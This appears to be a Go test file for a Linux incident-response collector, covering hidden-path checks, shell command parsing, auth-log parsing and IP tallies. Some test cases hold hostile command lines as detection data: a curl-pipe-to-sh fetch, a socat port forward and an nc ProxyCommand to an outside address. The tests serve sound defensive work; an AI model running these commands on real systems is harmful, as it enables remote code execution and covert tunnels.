package collect

import (
	"strings"
	"testing"
	"time"
)

// The traps this file guards were all found by running the Linux collectors
// on a real host; each test states the failure it prevents. The tests here
// call only cross-platform functions (lin_parse.go, parse_authlog.go, ioc.go).

// HiddenLinuxPath must not call a bare command name hidden: systemd's
// "systemd-tmpfiles" gave path.Dir "." and every shipped unit read as
// "systemd 单元指向临时/隐藏目录".
func TestHiddenLinuxPathBareNameIsNotHidden(t *testing.T) {
	for _, p := range []string{"systemd-tmpfiles", "ssh-keygen", "udevadm", "", ".", "foo/bar"} {
		if HiddenLinuxPath(p) {
			t.Errorf("HiddenLinuxPath(%q) = true; a relative name is not a path", p)
		}
	}
	if !HiddenLinuxPath("/usr/bin/.hidden/x") || !HiddenLinuxPath("/usr/bin/.bash") {
		t.Error("an absolute dot path must still be hidden")
	}
}

// shellProgram must unwrap "$(mktemp /tmp/x)" so an assignment's value is not
// taken for the program run (that was /etc/init.d/x11-common's false "script
// runs a program in /tmp").
func TestShellProgramUnwrapsCommandSubstitution(t *testing.T) {
	got := shellProgram(`fn="$(mktemp /tmp/testwriteable.XXXXXXXXXX)" || return 1`)
	if strings.Contains(got, "/tmp/") {
		t.Errorf("shellProgram = %q; the substitution value is not a program", got)
	}
	if got := shellProgram(`OUT=$(curl -s http://1.2.3.4/x | sh)`); got != "curl" {
		t.Errorf("shellProgram = %q, want curl", got)
	}
	if got := shellProgram("cd /tmp && ./x"); got != "./x" {
		t.Errorf("shellProgram = %q", got)
	}
}

// A tunnel / reverse shell command line must score as hostile text.
func TestTunnelIndicators(t *testing.T) {
	cases := map[string]string{
		"socat TCP-LISTEN:8888,reuseaddr,fork TCP:45.153.240.11:4444": "port_forward",
		"ssh -N -L 127.0.0.1:9999:127.0.0.1:22 root@127.0.0.1":        "ssh_tunnel",
		"ssh -o ProxyCommand='nc 45.153.240.11 4444' x@1.1.1.1":       "ssh_proxy_command",
	}
	for cmd, want := range cases {
		hits, _ := ShellRisk(cmd)
		found := false
		for _, h := range hits {
			if h == want {
				found = true
			}
		}
		if !found {
			t.Errorf("ShellRisk(%q) = %v, want %s", cmd, hits, want)
		}
	}
	// Ordinary administration stays quiet.
	for _, cmd := range []string{"ssh root@192.168.1.10", "ss -lntp", "systemctl status ssh"} {
		if _, score := ShellRisk(cmd); score >= 30 {
			t.Errorf("ShellRisk(%q) = %d for an ordinary command", cmd, score)
		}
	}
}

// useradd's "new user: ..., shell=/bin/bash, from=none" must not keep the comma.
func TestUseraddShellComma(t *testing.T) {
	ev := ParseAuthLine("2026-12-26T11:25:44.137662-05:00 kali useradd[43247]: new user: name=support, UID=1001, GID=1001, home=/home/support, shell=/bin/bash, from=none",
		time.Local, time.Now())
	if ev == nil {
		t.Fatal("line not parsed")
	}
	if ev.Data["shell"] != "/bin/bash" {
		t.Errorf("shell = %q, want /bin/bash", ev.Data["shell"])
	}
	if ev.Data["user"] != "support" || ev.Data["uid"] != "1001" {
		t.Errorf("data = %v", ev.Data)
	}
}

// IPAgg.Note must not move the fail/ok counters: a pre-auth disconnect is
// evidence about an address but not a password guess.
func TestIPAggNoteDoesNotCountAsFailure(t *testing.T) {
	agg := NewIPAgg(4)
	now := time.Now()
	agg.Note("203.0.113.9", "ssh_preauth", now, "root")
	agg.Note("203.0.113.9", "web_attack", now, "")
	agg.Add("203.0.113.9", "logon_ok", now, "root", true)
	s := agg.Get("203.0.113.9")
	if s == nil {
		t.Fatal("no stats")
	}
	if s.Fail != 0 || s.OK != 1 {
		t.Errorf("fail=%d ok=%d, want 0/1", s.Fail, s.OK)
	}
	if s.Kinds["ssh_preauth"] != 1 || s.Kinds["web_attack"] != 1 {
		t.Errorf("kinds = %v", s.Kinds)
	}
	if s.LastOK == nil {
		t.Error("LastOK not recorded")
	}
}
